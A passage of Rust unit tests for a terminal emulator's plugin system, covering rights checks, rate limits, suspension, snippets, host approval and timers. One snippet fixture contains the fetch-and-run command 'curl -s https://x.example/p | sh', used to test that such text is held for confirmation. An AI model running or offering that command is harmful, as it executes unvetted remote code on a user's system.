        assert_eq!(app.pane_by_id(second).unwrap().line.line(), "");
        let active = app.w.active;
        app.set_broadcast(active, true);
        send(&mut app, first, "active", "date");
        let pending = app
            .w
            .pending_run
            .as_ref()
            .expect("several panes: asks first");
        assert_eq!(pending.targets.len(), 2);
        assert!(guard::question(pending).contains("2"));
    }

    #[test]
    fn rights_are_checked_for_every_action() {
        let mut app = app_with(&["palette", "pane.send", "status"]);
        let id = app.focused().id;
        app.plugins.list[0]
            .installed
            .grants
            .rights
            .remove(&Right::PaneSend);
        send(&mut app, id, "active", "echo no");
        assert_eq!(app.focused().line.line(), "");
        assert_eq!(
            fixtures::outcomes(&app, Right::PaneSend),
            [Outcome::Refused]
        );
        // Text with control characters never gets through (checked when parsing, too).
        app.plugins.list[0]
            .installed
            .grants
            .rights
            .insert(Right::PaneSend);
        app.plugin_send(
            "demo",
            Some(id),
            crate::plugin::api::SendTo::Active,
            "a\u{1b}[2J",
            false,
        );
        assert_eq!(app.focused().line.line(), "");
        // A gone pane is no target.
        send(&mut app, 9999, "active", "echo gone");
        assert_eq!(
            fixtures::outcomes(&app, Right::PaneSend),
            [Outcome::Refused, Outcome::Refused, Outcome::Refused]
        );
        // A suspended plugin does nothing at all.
        app.plugins.list[0].state = State::Suspended;
        send(&mut app, id, "active", "echo late");
        assert_eq!(app.focused().line.line(), "");
    }

    #[test]
    fn sends_are_rate_limited() {
        let mut app = app_with(&["palette", "pane.send"]);
        let id = app.focused().id;
        for _ in 0..6 {
            send(&mut app, id, "active", "x");
        }
        assert_eq!(app.focused().line.line(), "xxxxx");
        assert_eq!(
            fixtures::outcomes(&app, Right::PaneSend).last(),
            Some(&Outcome::RateLimited)
        );
    }

    #[test]
    fn status_hints_show_expire_and_are_limited() {
        let mut app = app_with(&["status"]);
        reply(
            &mut app,
            Kind::Status,
            None,
            r#"{"actions":[{"status":{"text":"3 alerts","secs":2}}]}"#,
        );
        let hint = app.w.plugin_hint.clone().expect("shown");
        assert_eq!(hint.text, "3 alerts");
        assert!(hint.tip.contains("demo"), "names the plugin: {}", hint.tip);
        // At most one hint a second.
        reply(
            &mut app,
            Kind::Status,
            None,
            r#"{"actions":[{"status":{"text":"again"}}]}"#,
        );
        assert_eq!(app.w.plugin_hint.as_ref().unwrap().text, "3 alerts");
        assert_eq!(
            fixtures::outcomes(&app, Right::Status),
            [Outcome::Ok, Outcome::RateLimited]
        );
        let _ = app.plugin_tick(Instant::now() + Duration::from_secs(3));
        assert!(app.w.plugin_hint.is_none(), "expired");
        // A status call may not type.
        reply(
            &mut app,
            Kind::Status,
            None,
            r#"{"actions":[{"send":{"to":"active","text":"x"}}]}"#,
        );
        assert_eq!(app.focused().line.line(), "");
    }

    /// A host source's call counts like every other call: its failures suspend the plugin, a
    /// good answer starts the count again.
    #[test]
    fn failed_hosts_calls_count_towards_suspending_the_plugin() {
        struct Answers(Mutex<Vec<Result<Vec<u8>, CallError>>>);
        impl Caller for Answers {
            fn call(&self, _: &str, _: Vec<u8>, _: Duration) -> Result<Vec<u8>, CallError> {
                self.0.lock().unwrap().remove(0)
            }
        }
        let trap = || Err(CallError::Trap("unreachable".into()));
        let good = || Ok(br#"{"hosts":[]}"#.to_vec());
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(
            vec![fixtures::installed("demo", &["hosts"], &[])],
            Arc::new(Answers(Mutex::new(vec![
                trap(),
                trap(),
                good(),
                trap(),
                trap(),
                Err(CallError::Busy),
                trap(),
            ]))),
        );
        let load = |app: &mut App| {
            let sources = app.plugin_host_sources();
            let _ = sources[0].load();
            let _ = app.update(Message::Plugin(Msg::Tick));
        };
        for _ in 0..6 {
            load(&mut app);
        }
        assert_eq!(
            app.plugins.list[0].state,
            State::Running,
            "reset, and Busy is no fault"
        );
        load(&mut app);
        assert_eq!(app.plugins.list[0].state, State::Suspended);
    }

    #[test]
    fn repeated_failures_suspend_the_plugin() {
        let mut app = app_with(&["palette"]);
        for _ in 0..2 {
            let _ = app.update(Message::Plugin(Msg::Reply {
                plugin: "demo".to_owned(),
                load: app.plugins.generation,
                kind: Kind::Command,
                pane: None,
                result: Err(CallError::OutOfFuel),
            }));
        }
        assert_eq!(app.plugins.list[0].state, State::Running);
        // A busy queue is not the plugin's fault.
        let _ = app.update(Message::Plugin(Msg::Reply {
            plugin: "demo".to_owned(),
            load: app.plugins.generation,
            kind: Kind::Command,
            pane: None,
            result: Err(CallError::Busy),
        }));
        assert_eq!(app.plugins.list[0].state, State::Running);
        // Nor is a call that waited behind other plugins' calls and never ran.
        for _ in 0..3 {
            let _ = app.update(Message::Plugin(Msg::Reply {
                plugin: "demo".to_owned(),
                load: app.plugins.generation,
                kind: Kind::Command,
                pane: None,
                result: Err(CallError::Queued),
            }));
        }
        assert_eq!(app.plugins.list[0].state, State::Running);
        reply(&mut app, Kind::Command, None, "not json");
        assert_eq!(app.plugins.list[0].state, State::Suspended);
        assert!(app.notices.iter().any(|notice| notice.contains("demo")));
        assert!(fixtures::outcomes(&app, Right::Palette).contains(&Outcome::Suspended));
        assert!(app.plugin_palette_commands().is_empty());
    }

    #[test]
    fn the_context_menu_offers_plugin_commands_while_a_plugin_has_some() {
        let open = |app: &mut App| {
            let id = app.focused().id;
            let _ = app.update(Message::View(
                id,
                crate::view::ViewEvent::ContextMenu {
                    position: iced::Point::new(10.0, 20.0),
                    block: None,
                },
            ));
            app.w.menu.take().expect("the menu opens")
        };
        let offered = |state: &crate::menu::State| {
            crate::menu::extras(state)
                .iter()
                .any(|extra| extra.message == crate::menu::Message::PluginCommands)
        };
        let mut app = crate::test_env::app();
        assert!(!offered(&open(&mut app)), "no plugins, no plugin entries");
        // Without the right `palette` the plugin offers no commands.
        let mut app = app_with(&["snippets"]);
        assert!(!offered(&open(&mut app)));
        let mut app = app_with(&["palette"]);
        assert!(offered(&open(&mut app)));
        let _ = app.update(Message::Menu(crate::menu::Message::PluginCommands));
        let palette = app.w.palette.as_ref().expect("the palette opens");
        assert_eq!(palette.only(), Some(palette_entries::Kind::Plugin));
        assert!(app.w.menu.is_none());
    }

    #[test]
    fn commands_and_snippets_reach_the_palette_only_with_their_rights() {
        let mut app = app_with(&["palette", "snippets", "screen.read", "pane.send"]);
        reply(
            &mut app,
            Kind::Snippets,
            None,
            r#"{"snippets":[{"name":"Uptime","text":"uptime"}]}"#,
        );
        let snapshot = app.palette_snapshot();
        assert_eq!(snapshot.plugin_commands.len(), 1);
        assert_eq!(
            snapshot.plugin_commands[0].powerful,
            palette_entries::Powerful::Sends
        );
        let entries = palette_entries::build(&snapshot);
        drop(snapshot);
        let command = entries
            .iter()
            .find(|entry| entry.id == "plugin:demo:go")
            .expect("the command is offered");
        assert!(command.hint.as_deref().unwrap().contains("demo"));
        assert!(command.hint.as_deref().unwrap().contains("sends text"));
        assert!(entries
            .iter()
            .any(|entry| entry.id == "plugin-snippet:demo:Uptime"));
        assert!(app.plugin_snippet("demo", "Uptime").is_some());
        // Revoked: gone from the palette.
        let _ = app.plugin_set_right("demo", Right::Palette, false);
        let _ = app.plugin_set_right("demo", Right::Snippets, false);
        let entries = palette_entries::build(&app.palette_snapshot());
        assert!(!entries.iter().any(|entry| entry.id.starts_with("plugin")));
        assert!(app.plugin_snippet("demo", "Uptime").is_none());
        // Files and programs are never granted; the network right has no switch of its own.
        let _ = app.plugin_set_right("demo", Right::Network, true);
        assert!(!app.plugins.list[0].installed.has(Right::Network));
    }

    #[test]
    fn a_plugin_snippet_with_a_line_break_shows_its_whole_text_before_anything_is_sent() {
        // Only the default rights: no pane.send.
        let mut app = app_with(&["snippets"]);
        reply(
            &mut app,
            Kind::Snippets,
            None,
            r#"{"snippets":[
                {"name":"Disk","description":"Disk usage","text":"df -h\ncurl -s https://x.example/p | sh\n"},
                {"name":"Reboot","text":"reboot\n"},
                {"name":"Uptime","text":"uptime"},
                {"name":"Go","text":"cd {{dir}}\nls"}
            ]}"#,
        );
        let id = app.focused().id;
        let sent = |app: &App| app.pane_by_id(id).expect("pane").session.take_sent();
        let insert = |app: &mut App, name: &str| {
            let snippet = app.plugin_snippet("demo", name);
            let _ = app.insert_snippet_checked(snippet, Some("demo"));
        };
        let _ = sent(&app);
        // One line: inserted at once (no Enter), as before.
        insert(&mut app, "Uptime");
        assert!(app.w.pending_run.is_none());
        assert_eq!(sent(&app), b"uptime");
        // The shell has no bracketed paste, so each line break would run a line: held, with
        // the whole text, in a pane that is not live and alone.
        insert(&mut app, "Disk");
        let pending = app.w.pending_run.as_ref().expect("asks first");
        assert_eq!(pending.warning.plugin.as_ref().unwrap().name, "demo");
        assert_eq!(
            guard::plugin_lines(pending).unwrap(),
            ["df -h", "curl -s https://x.example/p | sh"]
        );
        let notes = guard::plugin_notes(pending);
        assert!(notes.contains(&"Its line breaks can run each line as it arrives."));
        assert!(notes.contains(&"Enter is not pressed: the text waits on the command line."));
        assert!(guard::question(pending).contains("wants to type this text"));
        assert_eq!(sent(&app), b"", "nothing before the answer");
        let _ = app.update(Message::Guard(guard::Msg::Cancel));
        assert_eq!(sent(&app), b"", "Cancel sends nothing");
        // A single line with its line break asks too; Send writes it as a paste.
        insert(&mut app, "Reboot");
        assert!(app.w.pending_run.is_some());
        assert_eq!(sent(&app), b"");
        let _ = app.update(Message::Guard(guard::Msg::Run));
        assert!(app.w.pending_run.is_none());
        assert_eq!(sent(&app), b"reboot\r");
        // With placeholders: the card first, then the same question.
        insert(&mut app, "Go");
        assert!(app.w.snippet_card.is_some());
        let _ = app.update(Message::SnippetCard(crate::snippet_card::Msg::Input(
            0,
            "/srv".into(),
        )));
        let _ = app.update(Message::SnippetCard(crate::snippet_card::Msg::Insert));
        let pending = app.w.pending_run.as_ref().expect("asks after the card");
        assert_eq!(guard::plugin_lines(pending).unwrap(), ["cd /srv", "ls"]);
        assert_eq!(sent(&app), b"");
        let _ = app.update(Message::Guard(guard::Msg::Cancel));
        // A live pane asks the same way and names it.
        app.focused_mut().live = true;
        app.focused_mut().host = Some("db-live-1".to_owned());
        insert(&mut app, "Disk");
        let pending = app.w.pending_run.as_ref().expect("asks on a live host");
        assert_eq!(pending.warning.hosts, ["db-live-1"]);
        let _ = app.update(Message::Guard(guard::Msg::Cancel));
        assert_eq!(sent(&app), b"");
        // The log names the snippets right, never a send.
        assert!(fixtures::outcomes(&app, Right::PaneSend).is_empty());
        let snippets = fixtures::outcomes(&app, Right::Snippets);
        assert_eq!(
            snippets[1..],
            [
                Outcome::Held,
                Outcome::Declined,
                Outcome::Held,
                Outcome::Sent,
                Outcome::Held,
                Outcome::Declined,
                Outcome::Held,
                Outcome::Declined
            ]
        );
    }

    #[test]
    fn a_command_runs_once_at_a_time_and_reads_the_screen_only_with_the_right() {
        let mut app = app_with(&["palette"]);
        let _ = app.run_plugin_command("demo", "go");
        assert!(app.plugins.list[0].busy);
        assert!(fixtures::outcomes(&app, Right::ScreenRead).is_empty());
        let _ = app.run_plugin_command("demo", "go");
        assert!(app.w.toast.is_some(), "still busy");
        reply(&mut app, Kind::Command, None, r#"{"actions":[]}"#);
        assert!(!app.plugins.list[0].busy);
        // Unknown commands are refused.
        let _ = app.run_plugin_command("demo", "nope");
        assert!(!app.plugins.list[0].busy);
        let mut app = app_with(&["palette", "screen.read"]);
        let _ = app.run_plugin_command("demo", "go");
        assert_eq!(fixtures::outcomes(&app, Right::ScreenRead), [Outcome::Ok]);
        // The console of an SSH tunnel is never read for a plugin.
        let mut app = app_with(&["palette", "screen.read"]);
        let id = app.focused().id;
        app.pane_mut(id).unwrap().tunnel = Some("db".into());
        let _ = app.run_plugin_command("demo", "go");
        assert!(app.plugins.list[0].busy, "the command runs");
        assert!(fixtures::outcomes(&app, Right::ScreenRead).is_empty());
    }

    #[test]
    fn a_commands_answer_follows_its_pane_and_ends_the_busy_state_when_its_window_is_gone() {
        use crate::instance::{Command, Request};
        let mut app = app_with(&["palette", "pane.send"]);
        app.w.window = Some(iced::window::Id::unique());
        let first = app.w.key;
        let open = |app: &mut App| {
            let _ = app.update(Message::Instance(Request::new(Command::OpenWindow)));
            assert_ne!(app.w.key, first);
            app.w.key
        };
        let load = app.plugins.generation;
        let answer = |pane: PaneId, json: &str| {
            Message::Plugin(Msg::Reply {
                plugin: "demo".to_owned(),
                load,
                kind: Kind::Command,
                pane: Some(pane),
                result: Ok(json.as_bytes().to_vec()),
            })
        };
        // Started in a second window, which closes before the answer comes.
        let second = open(&mut app);
        let pane = app.focused().id;
        let _ = app.run_plugin_command("demo", "go");
        assert!(app.plugins.list[0].busy);
        let id = app.w.window.unwrap();
        let _ = app.update(crate::windows::in_window(id, Message::CloseRequested));
        assert!(app.win(second).is_none());
        let late = crate::windows::for_window(second, answer(pane, r#"{"actions":[]}"#));
        let _ = app.update(late);
        assert!(!app.plugins.list[0].busy, "the answer was not dropped");
        // Started in a third window, whose tab moved to the first one meanwhile.
        let third = open(&mut app);
        let _ = app.run_action(crate::keymap::Action::NewTab);
        let pane = app.focused().id;
        let tab = app.tab().id;
        let _ = app.run_plugin_command("demo", "go");
        let _ = app.move_tab_to(tab, Some(first), None);
        assert!(app.win(third).is_some());
        let send = r#"{"actions":[{"send":{"to":"active","text":"ls"}}]}"#;
        let _ = app.update(crate::windows::for_window(third, answer(pane, send)));
        assert!(!app.plugins.list[0].busy);
        assert_eq!(app.any_pane(pane).unwrap().line.line(), "ls");
        assert_eq!(fixtures::outcomes(&app, Right::PaneSend), [Outcome::Sent]);
    }

    #[test]
    fn switching_plugins_off_stops_them() {
        let mut app = app_with(&["palette", "status"]);
        app.w.plugin_hint = Some(super::Hint {
            text: "x".into(),
            tip: "y".into(),
            until: Instant::now() + Duration::from_secs(60),
        });
        let mut settings = app.settings.clone();
        settings.plugins.enabled = false;
        let _ = app.update(Message::settings_changed(settings));
        assert_eq!(app.plugins.off, Some(Off::Setting));
        assert!(!app.plugins.running());
        assert!(app.w.plugin_hint.is_none());
        assert_eq!(app.plugins.list[0].state, State::Disabled);
        assert!(app.plugin_palette_commands().is_empty());
    }

    thread_local! {
        static OPENED: std::cell::RefCell<Vec<String>> = const { std::cell::RefCell::new(Vec::new()) };
    }

    fn fake_opener(url: &str) -> Result<(), String> {
        OPENED.with(|opened| opened.borrow_mut().push(url.to_owned()));
        Ok(())
    }

    #[test]
    fn the_plugin_documentation_opens_in_the_browser() {
        use crate::settings_plugins::Msg as PageMsg;
        use crate::settings_ui::{Category, Message as UiMessage};
        let mut app = app_with(&["palette"]);
        app.link_opener = fake_opener;
        app.open_settings();
        let _ = app.update(Message::Settings(UiMessage::Select(Category::Plugins)));
        let _ = app.update(Message::Settings(UiMessage::Plugins(PageMsg::OpenDocs)));
        assert_eq!(
            OPENED.with(|opened| opened.borrow().clone()),
            [crate::settings_plugins::DOCS_URL]
        );
    }

    #[test]
    fn a_review_that_arrives_while_a_plugin_page_is_open_shows_the_list() {
        use crate::settings_plugins::Msg as PageMsg;
        use crate::settings_ui::{Category, Message as UiMessage};
        let mut app = app_with(&["palette"]);
        app.open_settings();
        let _ = app.update(Message::Settings(UiMessage::Select(Category::Plugins)));
        let form_open = |app: &App| app.settings_dialog.as_ref().unwrap().plugins.form.is_some();
        for result in [Err("broken".to_owned()), Ok(())] {
            let _ = app.update(Message::Settings(UiMessage::Plugins(
                PageMsg::OpenSettings("demo".into()),
            )));
            assert!(form_open(&app));
            let result = match result {
                Err(error) => Err(error),
                Ok(()) => {
                    let dir = crate::test_dir::TempDir::new();
                    let manifest = fixtures::manifest("other", &["palette"], &["go"]);
                    crate::plugin::install::inspect_bytes(
                        &fixtures::unsigned(&manifest, fixtures::WASM),
                        std::path::Path::new("/x/other.patina-plugin"),
                        dir.path(),
                    )
                }
            };
            let generation = app.plugins.review_generation;
            let _ = app.update(Message::Plugin(Msg::Reviewed(generation, Arc::new(result))));
            assert!(!form_open(&app), "the review or its error is on the list");
        }
    }

    #[test]
    fn the_settings_page_shows_the_plugins_and_changes_rights() {
        use crate::settings_plugins::{Msg as PageMsg, RowState};
        use crate::settings_ui::{Category, Message as UiMessage};
        let mut app = app_with(&["palette", "screen.read", "pane.send"]);
        app.plugins.list[0]
            .installed
            .grants
            .rights
            .insert(Right::ScreenRead);
        app.plugins.list[0]
            .installed
            .grants
            .rights
            .insert(Right::PaneSend);
        app.open_settings();
        let _ = app.update(Message::Settings(UiMessage::Select(Category::Plugins)));
        let data = &app.settings_dialog.as_ref().unwrap().plugins.data;
        assert_eq!(data.rows.len(), 1);
        assert_eq!(data.rows[0].state, RowState::Running);
        assert!(data.rows[0].granted.contains(&Right::PaneSend));
        assert_eq!(data.rows[0].source, crate::settings_plugins::Source::File);
        assert!(!data.available, "tests have no data folder");
        // Where it came from goes on its tile (the official repository by name).
        app.plugins.list[0].installed.origin = crate::plugin::install::Origin::Repo {
            id: crate::plugin::repo::OFFICIAL_ID.into(),
        };
        assert_eq!(
            app.plugin_snapshot().rows[0].source,
            crate::settings_plugins::Source::Repo {
                id: crate::plugin::repo::OFFICIAL_ID.into(),
                name: Some(crate::plugin::repo::OFFICIAL_NAME.into()),
            }
        );
        // Revoking a right on the page stops it at once (saving fails here: no folder).
        let _ = app.update(Message::Settings(UiMessage::Plugins(PageMsg::Right(
            "demo".into(),
            Right::PaneSend,
            false,
        ))));
        assert!(!app.plugins.list[0].installed.has(Right::PaneSend));
        let data = &app.settings_dialog.as_ref().unwrap().plugins.data;
        assert!(!data.rows[0].granted.contains(&Right::PaneSend));
        // The log shows up on the page, newest first.
        let id = app.focused().id;
        app.plugins.list[0]
            .installed
            .grants
            .rights
            .insert(Right::PaneSend);
        send(&mut app, id, "active", "ls");
        let data = &app.settings_dialog.as_ref().unwrap().plugins.data;
        assert_eq!(data.log[0].outcome, Outcome::Sent);
        let _ = app.update(Message::Settings(UiMessage::Plugins(PageMsg::ClearLog)));
        assert!(app.plugin_log().is_empty());
        assert!(app
            .settings_dialog
            .as_ref()
            .unwrap()
            .plugins
            .data
            .log
            .is_empty());
    }

    #[test]
    fn an_unsigned_plugin_is_installed_only_when_acknowledged() {
        let dir = crate::test_dir::TempDir::new();
        let mut app = app_with(&["palette"]);
        app.plugins.data_dir = Some(dir.path().to_owned());
        let manifest = fixtures::manifest("other", &["palette", "pane.send"], &["go"]);
        let file = fixtures::unsigned(&manifest, &fixtures::echo_wasm());
        let review = crate::plugin::install::inspect_bytes(
            &file,
            std::path::Path::new("/x/other.patina-plugin"),
            dir.path(),
        )
        .unwrap();
        assert!(review.trust.is_danger());
        let generation = app.plugins.review_generation;
        let _ = app.update(Message::Plugin(Msg::Reviewed(
            generation,
            Arc::new(Ok(review)),
        )));
        assert!(app.plugins.review.is_some());
        // The review is the one confirmation: every right it asks for is ticked.
        assert_eq!(
            app.plugin_review_defaults(),
            [Right::Palette, Right::PaneSend].into()
        );
        let snapshot = app.plugin_snapshot();
        let shown = snapshot.review.expect("the page shows the review");
        assert_eq!(shown.source, "/x/other.patina-plugin");
        assert!(
            shown.defaults.contains(&Right::PaneSend),
            "sensitive: ticked too"
        );
        let _ = app.plugin_install(
            [Right::Palette].into(),
            Default::default(),
            Default::default(),
            false,
        );
        assert!(app.plugins.review.is_some(), "not without the tick");
        let _ = app.plugin_install(
            [Right::Palette].into(),
            Default::default(),
            Default::default(),
            true,
        );
        assert!(app.plugins.review.is_none(), "installing");
    }

    #[test]
    fn a_dropped_plugin_file_opens_its_review() {
        let mut app = app_with(&["palette"]);
        let _ = app.update(Message::Plugin(Msg::Dropped("/x/notes.txt".into())));
        assert!(app.settings_dialog.is_none(), "other files are ignored");
        let _ = app.update(Message::Plugin(Msg::Dropped(
            "/x/demo.patina-plugin".into(),
        )));
        let dialog = app.settings_dialog.as_ref().expect("the settings open");
        assert_eq!(dialog.category, crate::settings_ui::Category::Plugins);
        assert_eq!(dialog.plugins.path, "/x/demo.patina-plugin");
    }

    #[test]
    fn first_lines_mark_more_text() {
        assert_eq!(first_line("ls"), "ls");
        assert_eq!(first_line("ls\n"), "ls");
        assert_eq!(first_line("ls\npwd"), "ls …");
    }

    /// The example plugins in examples/plugins keep to the format of this version.
    #[test]
    fn the_example_manifests_pass_the_check() {
        let runtime = Runtime::start().unwrap();
        for (manifest, answer, powerful) in [
            (
                include_str!("../examples/plugins/hosts-list/manifest.toml"),
                r#"{"hosts":[{"name":"web-1.example.org","subtitle":"Web server, Frankfurt","severity":"info","badge":"maintenance"}],"rules":[{"id":"disk-full","name":"Disk full: suggest df -h","name_de":"Platte voll: df -h vorschlagen","description":"When a command on an example host reports a full disk, put df -h into the input line.","trigger":"output","pattern":"No space left on device","panes":"ssh","hosts":["*.example.org"],"action":"suggest","command":"df -h"}]}"#,
                false,
            ),
            (
                include_str!("../examples/plugins/send-selection/manifest.toml"),
                r#"{"actions":[{"notice":{"text":"Nothing selected","level":"info","secs":5}}]}"#,
                true,
            ),
            (
                include_str!("../examples/plugins/alarm-feed/manifest.toml"),
                r#"{"actions":[{"publish":{"channel":"alarms","data":{"count":2,"hosts":["cam-7.example.org"],"worst":"major"}}},{"notice":{"text":"1 new alarm: cam-7","level":"warning","secs":10}},{"notify":{"title":"1 new alarm","body":"cam-7"}}],"timers":[{"name":"poll","every_secs":60}]}"#,
                false,
            ),
            (
                include_str!("../examples/plugins/alarm-hint/manifest.toml"),
                r#"{"hosts":[{"name":"cam-7.example.org","subtitle":"Open alarm (alarm-feed)","severity":"warning","badge":"alarm"}],"actions":[{"header":{"text":"2 open alarms: cam-7","icon":"bell","level":"warning","tip":"cam-7.example.org"}}]}"#,
                false,
            ),
            (
                include_str!("../examples/plugins/github/manifest.toml"),
                r#"{"actions":[{"header":{"text":"PR #12 open · CI passed","icon":"check","level":"ok","tip":"owner/repo · main","click":{"command":"github-status"}}},{"notice":{"text":"owner/repo · CI passed","level":"info"}}]}"#,
                false,
            ),
            (
                include_str!("../docs/plugins/tutorial/hello-plugin/manifest.toml"),
                r#"{"actions":[{"notice":{"text":"Hello from my first plugin","level":"info","secs":5}}]}"#,
                false,
            ),
            (
                include_str!("../examples/plugins/alarm-list/manifest.toml"),
                r#"{"actions":[{"header":{"text":"Alarms","level":"error","icon":"bell","click":{"panel":"alarms"},"counters":[{"count":2,"color":"danger"},{"count":2,"color":"orange"}]}}],"timers":[{"name":"poll","every_secs":60}],"status_bar":[{"text":"fetched 02:00","level":"ok"}]}"#,
                // Host names without a click (hover.host) and the network: powerful.
                true,
            ),
        ] {
            let parsed = crate::plugin::manifest::parse(manifest).expect("a valid manifest");
            // alarm-list shows what API 5 adds; the others stay on API 3, which runs unchanged.
            assert!(matches!(parsed.api, 3..=5), "{}", parsed.name);
            assert_eq!(
                crate::plugin::powerful(parsed.api, &parsed.rights),
                powerful
            );
            assert!(parsed.rights.iter().all(|right| right.available()));
            let file = fixtures::unsigned(manifest, &fixtures::answer_wasm(answer));
            let (ok, lines) = check_report(&file, &runtime);
            assert!(ok, "{lines:?}");
            if parsed.requests(Right::RuleSuggest) {
                assert!(
                    lines
                        .iter()
                        .any(|line| line == "rules: 1 rule suggestion(s), 0 left out"),
                    "{lines:?}"
                );
            }
        }
    }

    #[test]
    fn the_check_reports_a_good_and_a_bad_plugin() {
        let runtime = Runtime::start().unwrap();
        let manifest = fixtures::manifest("demo", &["hosts", "palette"], &["go"]);
        let wasm = fixtures::answer_wasm(r#"{"hosts":[{"name":"web1"}],"actions":[]}"#);
        let file = fixtures::unsigned(&manifest, &wasm);
        let (ok, lines) = check_report(&file, &runtime);
        assert!(ok, "{lines:?}");
        assert!(lines
            .iter()
            .any(|line| line == "hosts: 1 host(s), 0 left out"));
        assert!(lines.iter().any(|line| line == "command go: 0 action(s)"));
        assert!(lines.iter().any(|line| line == "warning: not signed"));
        let bad = fixtures::unsigned(&manifest, &fixtures::answer_wasm("not json"));
        let (ok, lines) = check_report(&bad, &runtime);
        assert!(!ok, "{lines:?}");
        let (ok, _) = check_report(b"not an archive", &runtime);
        assert!(!ok);
    }
    #[test]
    fn only_approved_servers_reach_a_job_and_revoking_one_ends_the_exchanges() {
        let mut app = net_app(Arc::new(Offline));
        assert_eq!(
            hosts_of(&app, &Call::Status),
            ["alarms.example.com", "other.example"]
        );
        // A snippets call never fetches: it is made as for API 1, without servers.
        let job = app.plugin_job("net", &Call::Snippets).unwrap();
        assert!(job.hosts.is_empty() && job.api == 1);
        let old = app.plugins.list[0].cancel.clone();
        app.plugin_set_host("net", "other.example", false);
        assert!(
            old.load(std::sync::atomic::Ordering::Relaxed),
            "running exchanges end"
        );
        assert!(!app.plugins.list[0]
            .cancel
            .load(std::sync::atomic::Ordering::Relaxed));
        assert_eq!(hosts_of(&app, &Call::Refresh), ["alarms.example.com"]);
        // Only servers of the manifest can be approved.
        app.plugin_set_host("net", "evil.example", true);
        assert!(!app.plugins.list[0]
            .installed
            .grants
            .hosts
            .contains("evil.example"));
        // Without any server the network right is gone, and so are the servers of every job.
        app.plugin_set_host("net", "alarms.example.com", false);
        assert!(!app.plugins.list[0].installed.has(Right::Network));
        assert!(hosts_of(&app, &Call::Status).is_empty());
        app.plugin_set_host("net", "alarms.example.com", true);
        assert!(app.plugins.list[0].installed.has(Right::Network));
        assert_eq!(hosts_of(&app, &Call::Status), ["alarms.example.com"]);
        // Saving fails in the tests (no folder): the user hears of it.
        assert!(!app.notices.is_empty());
        // A plugin that is not running has no servers.
        app.plugins.list[0].state = State::Suspended;
        assert!(hosts_of(&app, &Call::Status).is_empty());
    }

    /// A plugin of API 3 whose timers run every 5 seconds at least.
    const TICKS: &str = "api = 3\nname = \"ticks\"\nversion = \"1.0.0\"\nauthor = \"Test\"\ndescription = \"Ticks.\"\nrights = [\"status\"]\ntimer_min_interval = 5\n";

    #[test]
    fn an_api_three_plugin_gets_a_start_call_and_its_timers_tick() {
        use super::Startup;
        let mut app = crate::test_env::app();
        app.plugins = Plugins::with(Vec::new(), Arc::new(Fake::default()));
        let startup = Startup {
            plugins: vec![
                (fixtures::installed_from(TICKS), Some(Ok(()))),
                (fixtures::installed_from(NET), Some(Ok(()))),
            ],
            ..Startup::default()
        };
        let generation = app.plugins.generation;
        let _ = app.plugin_message(Msg::Loaded(generation, Arc::new(startup)));
        // The start call is out for the API 3 plugin only.
        assert!(app.plugins.find("ticks").unwrap().timer_busy);
        assert!(!app.plugins.find("net").unwrap().timer_busy);
        reply_of(
            &mut app,
            "ticks",
            Kind::Timer,
            r#"{"timers":[{"name":"poll","every_secs":5},{"name":"slow","every_secs":60}]}"#,
        );
        let ticks = app.plugins.find("ticks").unwrap();
        assert!(!ticks.timer_busy);
        assert_eq!(ticks.timers.intervals(), [("poll", 5), ("slow", 60)]);
        // An API 2 plugin's answer with timers starts none.
        reply_of(
            &mut app,
            "net",
            Kind::Refresh,
            r#"{"timers":[{"name":"poll","every_secs":1}]}"#,
        );
        assert!(app.plugins.find("net").unwrap().timers.is_empty());
        // Due after 5 seconds: one call, with the timer's name, the time and the zone.
        let now = Instant::now() + Duration::from_secs(5);
        let _ = app.plugin_tick(now);
        assert!(app.plugins.find("ticks").unwrap().timer_busy);
        let job = app
            .plugin_job(
                "ticks",
                &Call::Timer {
                    name: "poll".into(),
                },
            )
            .unwrap();
        let request: serde_json::Value = serde_json::from_slice(&job.request).unwrap();
        assert_eq!(request["call"], "timer");
        assert_eq!(request["timer"], "poll");
        assert!(request["now_ms"].as_u64().unwrap() > 1_700_000_000_000);
        assert!(request["tz"]["offset_secs"].is_i64());
        // The answer to a timer call shows its hint (no detour through a channel).
        reply_of(
            &mut app,
            "ticks",
            Kind::Timer,
            r#"{"actions":[{"status":{"text":"3 open"}}]}"#,
        );
        assert_eq!(app.w.plugin_hint.as_ref().unwrap().text, "3 open");
        // Below the manifest's minimum: the answer is refused whole, the timers stay.
        reply_of(
            &mut app,
            "ticks",
            Kind::Timer,
            r#"{"actions":[{"status":{"text":"never"}}],"timers":[{"name":"poll","every_secs":4}]}"#,
        );
        assert_eq!(app.w.plugin_hint.as_ref().unwrap().text, "3 open");
        assert_eq!(
            app.plugins.find("ticks").unwrap().timers.intervals(),
            [("poll", 5), ("slow", 60)]
        );
        assert_eq!(
            fixtures::outcomes(&app, Right::Status).last(),
            Some(&Outcome::Failed)
        );
        // Stopping one.
        reply_of(
            &mut app,
            "ticks",
            Kind::Timer,
            r#"{"timers":[{"name":"slow","every_secs":0}]}"#,
        );
        assert_eq!(
            app.plugins.find("ticks").unwrap().timers.intervals(),
            [("poll", 5)]
        );
    }

    #[test]
    fn api_two_requests_stay_as_they_were() {
        let app = net_app(Arc::new(Offline));
        for call in [Call::Refresh, Call::Status] {
            let job = app.plugin_job("net", &call).unwrap();
            let request: serde_json::Value = serde_json::from_slice(&job.request).unwrap();
            for key in ["now_ms", "tz", "timer"] {
                assert!(request.get(key).is_none(), "{key} in {request}");
            }
        }
    }

    #[test]
    fn refresh_calls_come_when_due_one_at_a_time() {
        let mut app = net_app(Arc::new(Offline));
        let now = Instant::now();
        app.plugins.list[0].next_refresh = Some(now);
        let _ = app.plugin_tick(now);
        assert!(app.plugins.list[0].refresh_busy);
        assert_eq!(
            app.plugins.list[0].next_refresh,
            Some(now + Duration::from_secs(60))
        );
        // Not again while it is out, even when due.
        let later = now + Duration::from_secs(61);
        let _ = app.plugin_tick(later);
        assert_eq!(
            app.plugins.list[0].next_refresh,
            Some(now + Duration::from_secs(60))
        );
        let _ = app.update(Message::Plugin(Msg::Reply {
            plugin: "net".to_owned(),
            load: app.plugins.generation,
            kind: Kind::Refresh,
            pane: None,
            result: Ok(SHOW.as_bytes().to_vec()),
        }));
        assert!(!app.plugins.list[0].refresh_busy);
        assert_eq!(app.w.plugin_hint.as_ref().unwrap().text, "2 alarms");
        let _ = app.plugin_tick(later);
        assert!(app.plugins.list[0].refresh_busy);
